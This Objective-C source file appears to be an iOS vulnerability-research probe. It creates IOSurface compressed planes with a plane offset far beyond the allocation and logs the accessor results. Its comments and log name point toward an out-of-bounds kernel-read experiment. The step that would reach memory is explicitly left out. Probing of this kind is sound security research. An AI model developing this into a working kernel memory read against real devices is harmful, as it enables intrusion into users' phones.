// poc_m2s_offset_readback.m
//
// SAFE device-side probe (no transform, no bind, no DMA):
// does this iPhone accept a type-3 / address-format-5 compressed plane whose
// IOSurfacePlaneOffset (0x100000) is far outside its (4288-byte) allocation,
// and what do the plane accessors report back?
//
// This is the create-only half of the offset experiment. The transform that
// would test whether the offset reaches the programmed DVA is NOT run here:
// the static condition in the static analysis did not establish that the
// plane offset is added to the plane-table DVA (request+0x98/+0xa0).
//
// Crash oracle only: nothing is dereferenced past the mapping.

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <stdarg.h>
#import <stdint.h>
#import <stdio.h>
#import <string.h>
#import <unistd.h>

typedef struct __IOSurface *IOSurfaceRef;

typedef IOSurfaceRef (*ios_create_t)(CFDictionaryRef);
typedef uint32_t     (*ios_get_id_t)(IOSurfaceRef);
typedef size_t       (*ios_get_w_t)(IOSurfaceRef);
typedef size_t       (*ios_get_h_t)(IOSurfaceRef);
typedef size_t       (*ios_get_bpr_t)(IOSurfaceRef);
typedef size_t       (*ios_get_alloc_t)(IOSurfaceRef);
typedef size_t       (*ios_get_planes_t)(IOSurfaceRef);
typedef size_t       (*ios_get_plane_size_t)(IOSurfaceRef, size_t);
typedef size_t       (*ios_get_plane_off_t)(IOSurfaceRef, size_t);
typedef void *       (*ios_get_base_t)(IOSurfaceRef);
typedef void *       (*ios_get_base_plane_t)(IOSurfaceRef, size_t);
typedef uint32_t     (*ios_plane_u32_t)(IOSurfaceRef, size_t);

static ios_create_t      ios_create;
static ios_get_id_t      ios_get_id;
static ios_get_w_t       ios_get_w;
static ios_get_h_t       ios_get_h;
static ios_get_bpr_t     ios_get_bpr;
static ios_get_alloc_t   ios_get_alloc;
static ios_get_planes_t  ios_get_planes;
static ios_get_plane_size_t ios_get_plane_size;
static ios_get_plane_off_t  ios_get_plane_off;
static ios_get_base_t    ios_get_base;
static ios_get_base_plane_t ios_get_base_plane;
static ios_plane_u32_t   ios_get_comp_type;
static ios_plane_u32_t   ios_get_addr_fmt;
static ios_plane_u32_t   ios_get_wict;
static ios_plane_u32_t   ios_get_hict;
static ios_plane_u32_t   ios_get_bptd;
static ios_plane_u32_t   ios_get_bprtd;

static int gFD = -1;

static void logOpen(void) {
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                                   NSUserDomainMask, YES);
    if (docs.count == 0) return;
    NSString *p = [docs.firstObject stringByAppendingPathComponent:@"kread_m2s_offset.log"];
    gFD = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    printf("M2S-OFF log: %s fd=%d\n", p.fileSystemRepresentation, gFD);
}

static void LOG(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    printf("%s\n", s.UTF8String);
    if (gFD < 0) return;
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    const uint8_t *b = d.bytes; size_t left = d.length;
    while (left > 0) { ssize_t n = write(gFD, b, left); if (n <= 0) break; b += n; left -= (size_t)n; }
    fsync(gFD);
}

static void set_num(CFMutableDictionaryRef d, CFStringRef k, int64_t v) {
    CFNumberRef n = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &v);
    CFDictionarySetValue(d, k, n);
    CFRelease(n);
}
static CFMutableDictionaryRef new_dict(void) {
    return CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
}

// type-3 / af-5 plane, same shape the device accepted in the pitch run.
static IOSurfaceRef make_plane(NSString *tag, uint32_t w, uint32_t h,
                               uint32_t bptd, uint64_t planeOffset) {
    if (!ios_create) return NULL;
    uint64_t tile = 16;
    uint64_t tilesX = (w + tile - 1) / tile;
    uint64_t tilesY = (h + tile - 1) / tile;
    uint64_t bprtd = tilesX * bptd;
    uint64_t bprh = tilesX * 8;
    uint64_t dataRegion = tilesY * bprtd;
    uint64_t hdrRegion = ((tilesY * bprh) + 127) & ~127ull;
    uint64_t planeSize = dataRegion + hdrRegion;
    uint64_t alloc = planeSize + 64;

    CFMutableDictionaryRef p = new_dict();
    set_num(p, CFSTR("IOSurfaceAllocSize"), (int64_t)alloc);
    set_num(p, CFSTR("IOSurfaceElementHeight"), 1);
    set_num(p, CFSTR("IOSurfaceElementWidth"), 1);
    set_num(p, CFSTR("IOSurfaceHeight"), h);
    set_num(p, CFSTR("IOSurfacePixelFormat"), 'BGRA');
    set_num(p, CFSTR("IOSurfacePixelSizeCastingAllowed"), 1);
    set_num(p, CFSTR("IOSurfaceSubsampling"), 1);
    set_num(p, CFSTR("IOSurfaceWidth"), w);

    CFMutableDictionaryRef pl = new_dict();
    set_num(pl, CFSTR("IOSurfaceAddressFormat"), 5);
    set_num(pl, CFSTR("IOSurfacePlaneBase"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneBitsPerElement"), 32);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerCompressedTileHeader"), 8);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerElement"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups"), bprh);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerTileData"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileDataRegionOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeaderRegionOffset"), dataRegion);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressionType"), 3);
    set_num(pl, CFSTR("IOSurfacePlaneElementHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneElementWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneHeight"), h);
    set_num(pl, CFSTR("IOSurfacePlaneHeightInCompressedTiles"), tilesY);
    set_num(pl, CFSTR("IOSurfacePlaneHorizontalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneOffset"), (int64_t)planeOffset);
    set_num(pl, CFSTR("IOSurfacePlaneSize"), planeSize);
    set_num(pl, CFSTR("IOSurfacePlaneVerticalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneWidth"), w);
    set_num(pl, CFSTR("IOSurfacePlaneWidthInCompressedTiles"), tilesX);

    const void *one = pl;
    CFArrayRef arr = CFArrayCreate(kCFAllocatorDefault, &one, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(p, CFSTR("IOSurfacePlaneInfo"), arr);
    CFRelease(arr); CFRelease(pl);

    IOSurfaceRef s = ios_create(p);
    LOG(@"M2S-OFF make %@ w=%u h=%u bptd=%u planeOffset=0x%llx planeSize=%llu alloc=%llu -> %s",
        tag, w, h, bptd, (unsigned long long)planeOffset,
        (unsigned long long)planeSize, (unsigned long long)alloc, s ? "OK" : "NULL");
    CFRelease(p);
    return s;
}

static void describe(NSString *tag, IOSurfaceRef s) {
    if (!s) { LOG(@"M2S-OFF %@ surface=NULL", tag); return; }
    size_t n = ios_get_planes ? ios_get_planes(s) : 0;
    void *base = ios_get_base ? ios_get_base(s) : NULL;
    LOG(@"M2S-OFF %@ id=%u %zux%zu bpr=%zu alloc=0x%zx planes=%zu base=%p",
        tag, ios_get_id ? ios_get_id(s) : 0,
        ios_get_w ? ios_get_w(s) : 0, ios_get_h ? ios_get_h(s) : 0,
        ios_get_bpr ? ios_get_bpr(s) : 0, ios_get_alloc ? ios_get_alloc(s) : 0, n, base);
    for (size_t i = 0; i < n && i < 4; i++) {
        void *pb = ios_get_base_plane ? ios_get_base_plane(s, i) : NULL;
        LOG(@"M2S-OFF %@ plane[%zu] off=0x%zx size=0x%zx ct=%u af=%u tiles=%ux%u bptd=%u bprtd=%u basePlane=%p delta=%lld",
            tag, i,
            ios_get_plane_off ? ios_get_plane_off(s, i) : 0,
            ios_get_plane_size ? ios_get_plane_size(s, i) : 0,
            ios_get_comp_type ? ios_get_comp_type(s, i) : 0xffffffffu,
            ios_get_addr_fmt ? ios_get_addr_fmt(s, i) : 0xffffffffu,
            ios_get_wict ? ios_get_wict(s, i) : 0xffffffffu,
            ios_get_hict ? ios_get_hict(s, i) : 0xffffffffu,
            ios_get_bptd ? ios_get_bptd(s, i) : 0xffffffffu,
            ios_get_bprtd ? ios_get_bprtd(s, i) : 0xffffffffu,
            pb,
            (pb && base) ? (long long)((uint8_t *)pb - (uint8_t *)base) : -1LL);
    }
}

int main(int argc, char **argv) {
    @autoreleasepool {
        logOpen();
        LOG(@"M2S-OFF-BEGIN create-only plane-offset probe on device (no transform)");

        void *ios = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW | RTLD_LOCAL);
        if (!ios) ios = RTLD_DEFAULT;
#define SYM(h, v, n) do { (v) = (typeof(v))dlsym(h, n); if (!(v)) (v) = (typeof(v))dlsym(RTLD_DEFAULT, n); } while (0)
        SYM(ios, ios_create,         "IOSurfaceCreate");
        SYM(ios, ios_get_id,         "IOSurfaceGetID");
        SYM(ios, ios_get_w,          "IOSurfaceGetWidth");
        SYM(ios, ios_get_h,          "IOSurfaceGetHeight");
        SYM(ios, ios_get_bpr,        "IOSurfaceGetBytesPerRow");
        SYM(ios, ios_get_alloc,      "IOSurfaceGetAllocSize");
        SYM(ios, ios_get_planes,     "IOSurfaceGetPlaneCount");
        SYM(ios, ios_get_plane_size, "IOSurfaceGetPlaneSize");
        SYM(ios, ios_get_plane_off,  "IOSurfaceGetPlaneOffset");
        SYM(ios, ios_get_base,       "IOSurfaceGetBaseAddress");
        SYM(ios, ios_get_base_plane, "IOSurfaceGetBaseAddressOfPlane");
        SYM(ios, ios_get_comp_type,  "IOSurfaceGetCompressionTypeOfPlane");
        SYM(ios, ios_get_addr_fmt,   "IOSurfaceGetAddressFormatOfPlane");
        SYM(ios, ios_get_wict,       "IOSurfaceGetWidthInCompressedTilesOfPlane");
        SYM(ios, ios_get_hict,       "IOSurfaceGetHeightInCompressedTilesOfPlane");
        SYM(ios, ios_get_bptd,       "IOSurfaceGetBytesPerTileDataOfPlane");
        SYM(ios, ios_get_bprtd,      "IOSurfaceGetBytesPerRowOfTileDataOfPlane");
#undef SYM

        LOG(@"M2S-OFF syms create=%p planeOff=%p basePlane=%p",
            (void *)ios_create, (void *)ios_get_plane_off, (void *)ios_get_base_plane);
        if (!ios_create) { LOG(@"M2S-OFF REFUSE no IOSurfaceCreate"); return 3; }

        IOSurfaceRef c = make_plane(@"control-offset0", 64, 16, 1024, 0);
        describe(@"control-offset0", c);
        if (c) CFRelease(c);

        IOSurfaceRef o = make_plane(@"offset-0x100000", 64, 16, 1024, 0x100000);
        describe(@"offset-0x100000", o);
        if (o) CFRelease(o);

        LOG(@"M2S-OFF-END (no transform was issued)");
    }
    return 0;
}
